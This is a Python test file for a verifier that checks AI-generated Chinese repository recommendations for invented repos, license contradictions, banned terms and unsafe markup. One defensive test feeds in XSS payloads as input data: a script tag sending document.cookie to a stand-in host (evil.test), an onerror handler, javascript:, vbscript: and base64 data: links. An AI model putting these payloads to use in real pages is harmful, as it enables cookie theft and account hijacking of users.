"""W2-4 tests for deterministic OutputVerifier behavior."""

from __future__ import annotations

import pytest

from app.services.verifier import OutputVerifier, verify_output


def test_verify_output_clean_technical_markdown_has_zero_false_positives() -> None:
    text = (
        "为您推荐两款自托管监控方案：\n\n"
        "1. **henrygd/beszel**：采用 **MIT** 许可证，基于 Python/Go 生态之外的纯 Go 实现，"
        "支持 `self-hosted/docker` 一键部署，接口返回 `application/json` 与 `text/plain`，"
        "支持 `http/https` 探针与 CI/CD 集成，配置文件位于 `app/core/config.py`，"
        "泛型结构如 `List<String>`，采集延迟 < 50ms。"
        "项目地址：[henrygd/beszel](https://github.com/henrygd/beszel)。\n"
        "2. **grafana/grafana**：采用 **AGPL-3.0** 协议，文档参考 "
        "https://grafana.com/docs/grafana/latest/setup-grafana/installation/docker/ 。"
    )
    res = verify_output(
        text,
        allowed_repos={"henrygd/beszel", "grafana/grafana"},
        repo_licenses={
            "henrygd/beszel": "MIT",
            "grafana/grafana": "AGPL-3.0",
        },
        mode="append",
    )
    assert res.ok is True
    assert res.violations == []
    assert res.append_note == ""
    assert res.sanitized_text == text


def test_verify_output_catches_hallucinated_repos_in_prose_and_github_urls() -> None:
    text = (
        "除了 `henrygd/beszel` 之外，你还可以试试 **fakeorg/super-monitor** "
        "以及 [phantom](https://github.com/ghost-ai/phantom-agent/blob/main/README.md) 。"
        "更多话题见 https://github.com/topics/monitoring 。"
    )
    res = verify_output(
        text,
        allowed_repos=["henrygd/beszel"],
        repo_licenses={"henrygd/beszel": "MIT"},
        mode="append",
    )
    assert res.ok is False
    unverified = [v.subject for v in res.violations if v.code == "unverified_repo"]
    assert unverified == ["ghost-ai/phantom-agent", "fakeorg/super-monitor"]
    assert "fakeorg/super-monitor" in res.append_note
    assert "ghost-ai/phantom-agent" in res.append_note


def test_verify_output_empty_whitelist_flags_any_invented_repo() -> None:
    res = verify_output(
        "虽然没有检索到结果，但我猜测 acme/nonexistent-rag 可以满足你。",
        allowed_repos=set(),
        repo_licenses={},
    )
    assert res.ok is False
    assert [v.subject for v in res.violations] == ["acme/nonexistent-rag"]


def test_verify_output_license_mismatch_and_negation_handling() -> None:
    # 1. 同一句/分段与表格中的许可证矛盾均应检出
    contradictory = (
        "### 1. henrygd/beszel\n"
        "- 部署：Docker Compose\n"
        "- 许可证：Apache-2.0（非常宽松）\n\n"
        "| 仓库 | 语言 | 协议 |\n"
        "| --- | --- | --- |\n"
        "| grafana/grafana | Go | MIT |\n"
    )
    res = verify_output(
        contradictory,
        allowed_repos=["henrygd/beszel", "grafana/grafana"],
        repo_licenses={
            "henrygd/beszel": "MIT",
            "grafana/grafana": "AGPL-3.0",
        },
    )
    assert res.ok is False
    mismatches = [v for v in res.violations if v.code == "license_mismatch"]
    assert len(mismatches) == 2
    by_repo = {v.subject: (v.expected, v.actual) for v in mismatches}
    assert by_repo["henrygd/beszel"] == ("MIT", "Apache-2.0")
    assert by_repo["grafana/grafana"] == ("AGPL-3.0", "MIT")
    assert "MIT" in res.append_note and "Apache-2.0" in res.append_note

    # 2. 否定陈述与排除背景说明不得误报为许可证矛盾
    negated = (
        "已按您的要求排除 AGPL-3.0 与不含 GPL-3.0 的传染性项目；"
        "推荐 **henrygd/beszel**，该项目采用 MIT 许可证（而非 AGPL-3.0）。"
    )
    clean = verify_output(
        negated,
        allowed_repos=["henrygd/beszel"],
        repo_licenses={"henrygd/beszel": "MIT"},
    )
    assert clean.ok is True
    assert clean.violations == []
    assert clean.append_note == ""


def test_verify_output_blocks_banned_terms_case_insensitively() -> None:
    text = "你可以直接下载一套现成的 cursor-rules 模板，或者导入 Dify Workflow / dify工作流。"
    res = verify_output(
        text,
        allowed_repos=[],
        repo_licenses={},
    )
    assert res.ok is False
    banned = [v.subject for v in res.violations if v.code == "banned_term"]
    assert banned == ["Cursor Rules", "Dify Workflow"]
    assert "Cursor Rules" in res.append_note
    assert "Dify Workflow" in res.append_note


def test_verify_output_strips_raw_html_and_unsafe_links_without_reflected_xss() -> None:
    malicious = (
        "推荐项目 `henrygd/beszel`。\n"
        "<script>fetch('https://evil.test/steal?c='+document.cookie)</script>"
        '<div class="injected">内部卡片</div>'
        "<img src=x onerror=alert(1)>"
        '<iframe src="https://evil.test/frame"></iframe>\n'
        "请点击 [一键安装](javascript:alert(document.domain)) 或 "
        "[查看报告](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==) "
        "以及 <vbscript:msgbox(1)>，正常链接保留 [GitHub](https://github.com/henrygd/beszel)。"
    )
    res = verify_output(
        malicious,
        allowed_repos=["henrygd/beszel"],
        repo_licenses={"henrygd/beszel": "MIT"},
        mode="append",
    )

    assert res.ok is False
    codes = set(res.violation_codes)
    assert "raw_html" in codes
    assert "unsafe_link" in codes

    # 危险 HTML 与恶意协议必须从 sanitized_text 中彻底剥离，正常文本与合法 https 链接保留
    assert "<script" not in res.sanitized_text.lower()
    assert "document.cookie" not in res.sanitized_text
    assert "<iframe" not in res.sanitized_text.lower()
    assert "onerror" not in res.sanitized_text.lower()
    assert "<div" not in res.sanitized_text.lower()
    assert "javascript:" not in res.sanitized_text.lower()
    assert "data:text/html" not in res.sanitized_text.lower()
    assert "vbscript:" not in res.sanitized_text.lower()
    assert "一键安装" in res.sanitized_text
    assert "[GitHub](https://github.com/henrygd/beszel)" in res.sanitized_text

    # 流尾修正注记不得反射任何原始攻击载荷
    assert "<script" not in res.append_note.lower()
    assert "javascript:" not in res.append_note.lower()
    assert "核验提示" in res.append_note


def test_output_verifier_class_and_retry_mode() -> None:
    verifier = OutputVerifier(
        allowed_repos=["henrygd/beszel"],
        repo_licenses={"henrygd/beszel": "MIT"},
        mode="retry",
    )
    res = verifier.verify("推荐 fake/repo，采用 GPL-3.0 协议。")
    assert res.ok is False
    assert set(res.violation_codes) == {"unverified_repo"}
    # retry 模式下由上层重试或替换，不生成流尾追加注记
    assert res.append_note == ""

    with pytest.raises(ValueError):
        verify_output("ok", allowed_repos=[], mode="invalid")  # type: ignore[arg-type]
